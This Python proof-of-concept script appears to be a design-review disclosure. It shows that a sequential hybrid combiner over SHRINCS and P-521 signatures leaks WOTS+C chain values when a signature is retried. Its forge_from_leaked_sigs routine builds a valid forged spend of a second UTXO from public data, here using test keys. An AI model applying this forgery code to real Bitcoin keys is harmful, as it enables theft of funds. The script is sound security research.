#!/usr/bin/env python3
"""
Reproducible proof that the Dec 7 Bitcoin cryptography upgrade design's
sequential hybrid combiner (Delving t/3338 -> t/3288: SHRINCS(msg || P521_sig))
breaks SHRINCS's own deterministic stateful retry-safety invariant (SHRINCS.md:1105)
under standard randomized P-521 signing (BIP-340 hedged aux_rand, HSM ECDSA, MuSig2/FROST),
enabling practical WOTS+C forgery of arbitrary future transactions across ALL UTXOs
sharing a static SHRINCS backup key.

Runs against the unmodified reference implementation impl/shrincs.py from
SHRINCS/shrincs-bip@f6ec72bce4835a4b881a759c464c34c1aeb6d7a8.
"""
import hashlib
import math
import os
import random
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import shrincs  # unmodified SHRINCS/shrincs-bip@f6ec72bc impl/shrincs.py

# ---------------------------------------------------------------------------
# 1. Exact P-521 (secp521r1) parameters (FIPS 186-5 / SEC 2)
# ---------------------------------------------------------------------------
P521_P = (1 << 521) - 1
P521_A = P521_P - 3
P521_B = 0x0051953EB9618E1C9A1F929A21A0B68540EEA2DA725B99B315F3B8B489918EF109E156193951EC7E937B1652C0BD3BB1BF073573DF883D2C34F1EF451FD46B503F00
P521_N = 0x01FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFA51868783BF2F966B7FCC0148F709A5D03BB5C9B8899C47AEBB6FB71E91386409
P521_GX = 0x00C6858E06B70404E9CD9E3ECB662395B4429C648139053FB521F828AF606B4D3DBAA14B5E77EFE75928FE1DC127A2FFA8DE3348B3C1856A429BF97E7E31C2E5BD66
P521_GY = 0x011839296A789A3BC0045C8A5FB42C7D1BD998F54449579B446817AFBD17273E662C97EE72995EF42640C550B9013FAD0761353C7086A272C24088BE94769FD16650


def modinv(a: int, m: int) -> int:
    return pow(a, -1, m)


def pt_add(P, Q):
    if P is None:
        return Q
    if Q is None:
        return P
    x1, y1 = P
    x2, y2 = Q
    if x1 == x2:
        if (y1 + y2) % P521_P == 0:
            return None
        lam = (3 * x1 * x1 + P521_A) * modinv(2 * y1, P521_P) % P521_P
    else:
        lam = (y2 - y1) * modinv(x2 - x1, P521_P) % P521_P
    x3 = (lam * lam - x1 - x2) % P521_P
    y3 = (lam * (x1 - x3) - y1) % P521_P
    return (x3, y3)


def pt_mul(k: int, P):
    R = None
    A = P
    while k > 0:
        if k & 1:
            R = pt_add(R, A)
        A = pt_add(A, A)
        k >>= 1
    return R


def lift_x_p521(x: int):
    if x >= P521_P:
        return None
    rhs = (pow(x, 3, P521_P) + P521_A * x + P521_B) % P521_P
    # p = 2^521 - 1 == 3 (mod 4) => sqrt(rhs) = rhs^((p+1)/4) = rhs^(2^519)
    y = pow(rhs, 1 << 519, P521_P)
    if (y * y) % P521_P != rhs:
        return None
    return (x, y if y % 2 == 0 else P521_P - y)


def p521_schnorr_sign_hedged(d0: int, msg32: bytes, aux_rand32: bytes) -> bytes:
    """
    BIP-340-style hedged P-521 Schnorr with RFC 9380 wide reduction (98 B SHAKE256 -> 784 bits,
    eliminating the 9-bit SHA-512 nonce bias of CVE-2024-31497).
    Returns 132-byte signature (66 B rx || 66 B s).
    """
    P = pt_mul(d0, (P521_GX, P521_GY))
    d = d0 if P[1] % 2 == 0 else P521_N - d0
    px = P[0].to_bytes(66, "big")
    t = bytes(a ^ b for a, b in zip(d.to_bytes(66, "big"), hashlib.shake_256(b"P521/aux" + aux_rand32).digest(66)))
    k_wide = int.from_bytes(hashlib.shake_256(b"P521/nonce" + t + px + msg32).digest(98), "big")
    k0 = k_wide % P521_N
    assert k0 != 0
    R = pt_mul(k0, (P521_GX, P521_GY))
    k = k0 if R[1] % 2 == 0 else P521_N - k0
    rx = R[0].to_bytes(66, "big")
    e = int.from_bytes(hashlib.shake_256(b"P521/challenge" + rx + px + msg32).digest(98), "big") % P521_N
    s = (k + e * d) % P521_N
    return rx + s.to_bytes(66, "big")


def p521_schnorr_verify(px: bytes, msg32: bytes, sig132: bytes) -> bool:
    if len(px) != 66 or len(sig132) != 132:
        return False
    P = lift_x_p521(int.from_bytes(px, "big"))
    r = int.from_bytes(sig132[:66], "big")
    s = int.from_bytes(sig132[66:], "big")
    if P is None or r >= P521_P or s >= P521_N:
        return False
    e = int.from_bytes(hashlib.shake_256(b"P521/challenge" + sig132[:66] + px + msg32).digest(98), "big") % P521_N
    sG = pt_mul(s, (P521_GX, P521_GY))
    neg_eP = pt_mul(P521_N - e, P)
    R = pt_add(sG, neg_eP)
    return R is not None and (R[1] % 2 == 0) and (R[0] == r)


# ---------------------------------------------------------------------------
# 2. Helper: exact WOTS+C index extraction & forgery probability (DP)
# ---------------------------------------------------------------------------
def exact_const_sum_count(mins, target_sum=240, max_digit=15):
    """Exact number of 32-digit tuples x with mins[i] <= x_i <= 15 and sum(x) == target_sum."""
    dp = {0: 1}
    for m in mins:
        ndp = {}
        for s, cnt in dp.items():
            for d in range(m, max_digit + 1):
                ns = s + d
                if ns <= target_sum:
                    ndp[ns] = ndp.get(ns, 0) + cnt
        dp = ndp
    return dp.get(target_sum, 0)


def parse_stateful_sig(sig: bytes, message: bytes, ctx: bytes, pk: bytes):
    """Extract (leaf_height, leaf_index, R, counter, indexes, chains[32], auth_path) from a valid stateful SHRINCS sig."""
    pk_seed, sl_root, sf_root = pk[0:16], pk[16:32], pk[32:48]
    leaf_height = sig[0]
    leaf_depth = shrincs.FXMSS_HEIGHT - leaf_height
    R = sig[1:17]
    idx_size = shrincs.ceildiv(min(leaf_depth, shrincs.FXMSS_INDEX_BITS), 8)
    leaf_index = int.from_bytes(sig[17 : 17 + idx_size], "big")
    fxmss_sig = sig[17 + idx_size :]
    counter = int.from_bytes(fxmss_sig[0:2], "big")
    chains = [fxmss_sig[2 + 16 * i : 2 + 16 * (i + 1)] for i in range(shrincs.WOTS_C_CHAIN_COUNT)]
    auth_path = fxmss_sig[2 + shrincs.WOTS_C_CHAINS_SIZE :]
    bound_msg = (0).to_bytes(1, "big") + len(ctx).to_bytes(1, "big") + ctx + sl_root + message
    digest = shrincs.H_msg_sf(R, pk_seed, sf_root, leaf_height, leaf_index, bound_msg)
    indexes = shrincs.wots_c_map_digest(pk_seed, digest, leaf_height, leaf_index, counter)
    assert indexes is not None
    return {
        "leaf_height": leaf_height,
        "leaf_index": leaf_index,
        "R": R,
        "counter": counter,
        "indexes": indexes,
        "chains": chains,
        "auth_path": auth_path,
    }


def forge_from_leaked_sigs(leaked_parsed_list, target_message: bytes, ctx: bytes, pk: bytes, max_R_trials=200000):
    """
    Pure public-data WOTS+C forgery against unmodified shrincs.py!
    Uses ONLY the leaked signatures and public key (ZERO sk_seed / sk_prf).
    """
    pk_seed, sl_root, sf_root = pk[0:16], pk[16:32], pk[32:48]
    leaf_height = leaked_parsed_list[0]["leaf_height"]
    leaf_index = leaked_parsed_list[0]["leaf_index"]
    auth_path = leaked_parsed_list[0]["auth_path"]
    leaf_depth = shrincs.FXMSS_HEIGHT - leaf_height
    idx_size = shrincs.ceildiv(min(leaf_depth, shrincs.FXMSS_INDEX_BITS), 8)

    # Best (lowest-index) revealed chain element per chain i
    best_idx = []
    best_val = []
    for i in range(shrincs.WOTS_C_CHAIN_COUNT):
        min_pos = min(range(len(leaked_parsed_list)), key=lambda j: leaked_parsed_list[j]["indexes"][i])
        best_idx.append(leaked_parsed_list[min_pos]["indexes"][i])
        best_val.append(leaked_parsed_list[min_pos]["chains"][i])

    bound_msg = (0).to_bytes(1, "big") + len(ctx).to_bytes(1, "big") + ctx + sl_root + target_message
    adrs_prefix10 = shrincs.WotsCGrind(leaf_height, leaf_index).to_bytes()[:10]
    leaf_bytes = leaf_height.to_bytes(1, "big") + leaf_index.to_bytes(8, "big")
    midstate = hashlib.sha256(pk_seed + b"\x00" * 48 + adrs_prefix10)

    total_grind_evals = 0
    t0 = time.perf_counter()
    for r_ctr in range(max_R_trials):
        R_cand = r_ctr.to_bytes(16, "big")
        inner = hashlib.sha256(R_cand + pk_seed + sf_root + leaf_bytes + bound_msg).digest()
        msg_digest = hashlib.sha256(R_cand + pk_seed + inner + leaf_bytes).digest()
        h_base = midstate.copy()
        h_base.update(msg_digest + b"\x00" * 8)
        for c in range(256):  # try 256 counters per R_cand (up to 65536 valid)
            total_grind_evals += 1
            h = h_base.copy()
            h.update(c.to_bytes(2, "big"))
            dig = h.digest()[:16]
            # Fast nibble extraction for 32 chains
            s = 0
            ok = True
            for bi in range(16):
                byte_val = dig[bi]
                hi = byte_val >> 4
                lo = byte_val & 0x0F
                if hi < best_idx[2 * bi] or lo < best_idx[2 * bi + 1]:
                    ok = False
                    break
                s += hi + lo
            if ok and s == shrincs.WOTS_C_CONSTANT_SUM:
                # Reconstruct valid forged WOTS+C signature by hashing forward from best_val!
                target_indexes = []
                for bi in range(16):
                    target_indexes.append(dig[bi] >> 4)
                    target_indexes.append(dig[bi] & 0x0F)
                forged_chains = []
                for i in range(shrincs.WOTS_C_CHAIN_COUNT):
                    steps = target_indexes[i] - best_idx[i]
                    assert steps >= 0
                    val = shrincs.wots_c_chain_iter(
                        best_val[i], best_idx[i], target_indexes[i], pk_seed, leaf_height, leaf_index, i
                    )
                    forged_chains.append(val)
                fxmss_sig = c.to_bytes(2, "big") + b"".join(forged_chains) + auth_path
                forged_sig = bytes([leaf_height]) + R_cand + leaf_index.to_bytes(idx_size, "big") + fxmss_sig
                dt = time.perf_counter() - t0
                return forged_sig, total_grind_evals, dt, best_idx
    return None, total_grind_evals, time.perf_counter() - t0, best_idx


# ---------------------------------------------------------------------------
# 3. Run full reproduction
# ---------------------------------------------------------------------------
def main():
    print("=== DEC 7 DESIGN: SEQUENTIAL COMBINER vs SHRINCS.md:1105 DETERMINISTIC RETRY ===")
    print("SHRINCS reference: SHRINCS/shrincs-bip@f6ec72bce4835a4b881a759c464c34c1aeb6d7a8")

    # Key generation (deterministic seed for 100% reproducibility)
    shrincs_seed = hashlib.sha256(b"dec7-test-shrincs-seed-0").digest() + hashlib.sha256(b"dec7-test-shrincs-seed-1").digest()[:16]
    sf_structure = bytes([shrincs.FXMSS_SHAPE_UNBALANCED, 31])  # UXMSS depth 31 (548 B first sig)
    t0 = time.perf_counter()
    sk_shrincs, pk_shrincs = shrincs.shrincs_keygen(shrincs_seed, sf_structure)
    print(f"\n1. Keygen: SHRINCS UXMSS-31 pk={len(pk_shrincs)} B ({time.perf_counter()-t0:.2f}s)")

    d_p521 = int.from_bytes(hashlib.shake_256(b"dec7-test-p521-privkey").digest(66), "big") % (P521_N - 1) + 1
    P_p521 = pt_mul(d_p521, (P521_GX, P521_GY))
    px_p521 = P_p521[0].to_bytes(66, "big")
    print(f"   P-521 x-only pk={len(px_p521)} B")

    ctx = b"bitcoin-tx-0xc2"
    msg_honest = hashlib.sha256(b"honest_bitcoin_tx_utxo_1_tapsighash").digest()  # 32-byte TapSighash

    # Produce 4 hedged BIP-340-style P-521 signatures on the EXACT SAME TapSighash
    p521_sigs = [
        p521_schnorr_sign_hedged(d_p521, msg_honest, hashlib.sha256(f"aux_rand_attempt_{i}".encode()).digest())
        for i in range(1, 5)
    ]
    for s in p521_sigs:
        assert p521_schnorr_verify(px_p521, msg_honest, s)
    assert len(set(p521_sigs)) == 4
    p521_sig_1, p521_sig_2, p521_sig_3, p521_sig_4 = p521_sigs
    print(f"\n2. P-521 hedged Schnorr on IDENTICAL TapSighash msg_honest:")
    print(f"   sig1={p521_sig_1[:8].hex()}... ({len(p521_sig_1)} B, valid=True)")
    print(f"   sig2={p521_sig_2[:8].hex()}... ({len(p521_sig_2)} B, valid=True)")
    print(f"   4 attempts -> {len(set(p521_sigs))} distinct valid P-521 signatures")

    # -----------------------------------------------------------------------
    # Control: Parallel Concatenation (SHRINCS.md:243-261)
    # -----------------------------------------------------------------------
    par_pqc_1 = shrincs.shrincs_sign(msg_honest, ctx, sk_shrincs, state_ctr=0, opt_rand=None)
    par_pqc_2 = shrincs.shrincs_sign(msg_honest, ctx, sk_shrincs, state_ctr=0, opt_rand=None)
    assert shrincs.shrincs_verify(msg_honest, par_pqc_1, ctx, pk_shrincs)
    assert par_pqc_1 == par_pqc_2
    print(f"\n3. CONTROL — Parallel Concatenation P521(msg) || SHRINCS(msg) on retry at state_ctr=0:")
    print(f"   len(sig_pqc) = {len(par_pqc_1)} B | sig_pqc_1 == sig_pqc_2: {par_pqc_1 == par_pqc_2} (0 chain leakage, SHRINCS.md:1105 PRESERVED)")

    # -----------------------------------------------------------------------
    # Attack: Dec 7 Sequential Combiner (t/3288 -> SHRINCS(msg || P521_sig))
    # -----------------------------------------------------------------------
    seq_pqcs = [shrincs.shrincs_sign(msg_honest + s, ctx, sk_shrincs, state_ctr=0, opt_rand=None) for s in p521_sigs]
    for s, q in zip(p521_sigs, seq_pqcs):
        assert shrincs.shrincs_verify(msg_honest + s, q, ctx, pk_shrincs)
    parsed = [parse_stateful_sig(q, msg_honest + s, ctx, pk_shrincs) for s, q in zip(p521_sigs, seq_pqcs)]

    print(f"\n4. ATTACK — Dec 7 Sequential Combiner SHRINCS(msg || P521_sig) on retries of IDENTICAL msg_honest at state_ctr=0:")
    print(f"   sig_pqc_1 == sig_pqc_2: {seq_pqcs[0] == seq_pqcs[1]} (SHRINCS.md:1105 BROKEN!)")
    print(f"   Leaf (height={parsed[0]['leaf_height']}, index={parsed[0]['leaf_index']}):")
    for k in (2, 3, 4):
        mins_k = [min(p["indexes"][i] for p in parsed[:k]) for i in range(32)]
        cnt_k = exact_const_sum_count(mins_k)
        bits_k = 128.0 - math.log2(cnt_k) if cnt_k > 0 else 128.0
        print(f"   After {k-1} retry(ies) ({k} sigs on SAME tx): sum(min_idx)={sum(mins_k):3d}/240 -> exact forgery work = 2^{bits_k:.2f} H_grind evals")

    # -----------------------------------------------------------------------
    # 4. LIVE END-TO-END FORGERY ON AN UNTOUCHED SECOND UTXO (UTXO #2)
    # -----------------------------------------------------------------------
    msg_evil_utxo2 = hashlib.sha256(b"attacker_drain_UTXO_2_different_address_and_value").digest()
    forged_p521_sig_utxo2 = p521_schnorr_sign_hedged(d_p521, msg_evil_utxo2, hashlib.sha256(b"attacker_forged_p521").digest())
    target_hybrid_msg = msg_evil_utxo2 + forged_p521_sig_utxo2

    print(f"\n5. EXECUTING LIVE END-TO-END FORGERY ON UNTOUCHED UTXO #2 (ZERO ACCESS TO sk_seed / sk_prf)...")
    # Pick smallest k among (2,3,4) whose exact work <= 2^20 so pure-Python demo finishes in <2 seconds
    used_k = 4
    for k in (2, 3, 4):
        mins_k = [min(p["indexes"][i] for p in parsed[:k]) for i in range(32)]
        bits_k = 128.0 - math.log2(exact_const_sum_count(mins_k))
        if bits_k <= 20.0:
            used_k = k
            break

    forged_sig, evals, dt, _ = forge_from_leaked_sigs(parsed[:used_k], target_hybrid_msg, ctx, pk_shrincs, max_R_trials=20000)
    assert forged_sig is not None, "Forgery search exceeded cap"
    verified_hybrid = shrincs.shrincs_verify(target_hybrid_msg, forged_sig, ctx, pk_shrincs)
    assert verified_hybrid is True
    print(f"   [FORGED HYBRID SPEND OF UTXO #2] (using {used_k} leaked sigs on IDENTICAL UTXO #1 tx):")
    print(f"     H_grind evals = {evals:,} in {dt:.3f}s | len(forged_sig) = {len(forged_sig)} B")
    print(f"     shrincs_verify(msg_evil_utxo2 || forged_p521_sig, forged_sig, ctx, pk_shrincs) = {verified_hybrid}")

    forged_pure, evals_p, dt_p, _ = forge_from_leaked_sigs(parsed[:used_k], msg_evil_utxo2, ctx, pk_shrincs, max_R_trials=20000)
    assert forged_pure is not None and shrincs.shrincs_verify(msg_evil_utxo2, forged_pure, ctx, pk_shrincs) is True
    print(f"   [FORGED PURE-SHRINCS SPEND OF UTXO #2] (NO P-521 break needed if static key reused in pure leaf):")
    print(f"     H_grind evals = {evals_p:,} in {dt_p:.3f}s | shrincs_verify(msg_evil_utxo2, forged_pure, ctx, pk_shrincs) = True")

    # -----------------------------------------------------------------------
    # 5. Exact 200-trial Monte Carlo over random WOTS+C constant-sum pairs
    # -----------------------------------------------------------------------
    print(f"\n6. 200-TRIAL MONTE CARLO: EXACT FORGERY COST AFTER 1 RETRY (2 SIGS) & 2 RETRIES (3 SIGS)")
    rng = random.Random(20261208)

    def sample_const_sum_tuple():
        # Rejection sample directly using SHA-256 (exact distribution of H_grind!)
        ctr = rng.getrandbits(64)
        while True:
            dig = hashlib.sha256(ctr.to_bytes(8, "big")).digest()[:16]
            ctr += 1
            tup = []
            s = 0
            for b in dig:
                hi, lo = b >> 4, b & 0x0F
                tup.append(hi)
                tup.append(lo)
                s += hi + lo
            if s == 240:
                return tup

    bits_list_2 = []
    bits_list_3 = []
    min_sums_2 = []
    for _ in range(200):
        t1 = sample_const_sum_tuple()
        t2 = sample_const_sum_tuple()
        t3 = sample_const_sum_tuple()
        m2 = [min(a, b) for a, b in zip(t1, t2)]
        m3 = [min(a, b, c) for a, b, c in zip(t1, t2, t3)]
        min_sums_2.append(sum(m2))
        c2 = exact_const_sum_count(m2)
        c3 = exact_const_sum_count(m3)
        bits_list_2.append(128.0 - math.log2(c2))
        bits_list_3.append(128.0 - math.log2(c3))

    bits_list_2.sort()
    bits_list_3.sort()
    print(f"   1 retry (2 sigs on SAME tx):  min={bits_list_2[0]:.2f} b | p10={bits_list_2[20]:.2f} b | median={bits_list_2[100]:.2f} b | p90={bits_list_2[180]:.2f} b | max={bits_list_2[-1]:.2f} b")
    print(f"   Mean sum(min_idx) after 1 retry: {sum(min_sums_2)/len(min_sums_2):.2f} / 240")
    print(f"   2 retries (3 sigs on SAME tx): min={bits_list_3[0]:.2f} b | p10={bits_list_3[20]:.2f} b | median={bits_list_3[100]:.2f} b | p90={bits_list_3[180]:.2f} b | max={bits_list_3[-1]:.2f} b")
    print(f"   (Compare: intact SHRINCS stateful security = 128.00 bits; single laptop CPU ~2^25 SHA256/s; single GPU ~2^35 SHA256/s)")

    # -----------------------------------------------------------------------
    # 6. Exact 1-in, 2-out P2MR depth-1 hybrid vByte comparison (0 B overhead for parallel)
    # -----------------------------------------------------------------------
    base_bytes = 4 + 1 + 36 + 1 + 4 + 1 + 2 * (8 + 1 + 34) + 4  # 137 B non-witness
    # 115 B pubkey (1B flag + 66B P521 x-only + 48B SHRINCS) > 75 B => OP_PUSHDATA1 (0x4c 0x73) + 115B + OP_CHECKSIG = 118 B script; +1 B varint = 119 B
    leaf_script = 1 + (2 + 115 + 1)  # 119 B in witness
    ctrl_block = 1 + 33  # varint(33) + 1B control + 32B sibling = 34 B
    for label, sig_len in [("Hybrid stateful (UXMSS depth 1)", 132 + 548 + 1), ("Hybrid stateless (SLH-DSA)", 132 + 5777 + 1)]:
        wit = 1 + (3 if sig_len >= 253 else 1) + sig_len + leaf_script + ctrl_block
        wu = base_bytes * 4 + 2 + wit
        vb = (wu + 3) // 4
        print(f"   {label:34s}: sig={sig_len:4d} B | witness={wit:4d} B | {wu:4d} WU = {vb:4d} vB (parallel vs sequential delta: 0 B)")


if __name__ == "__main__":
    main()
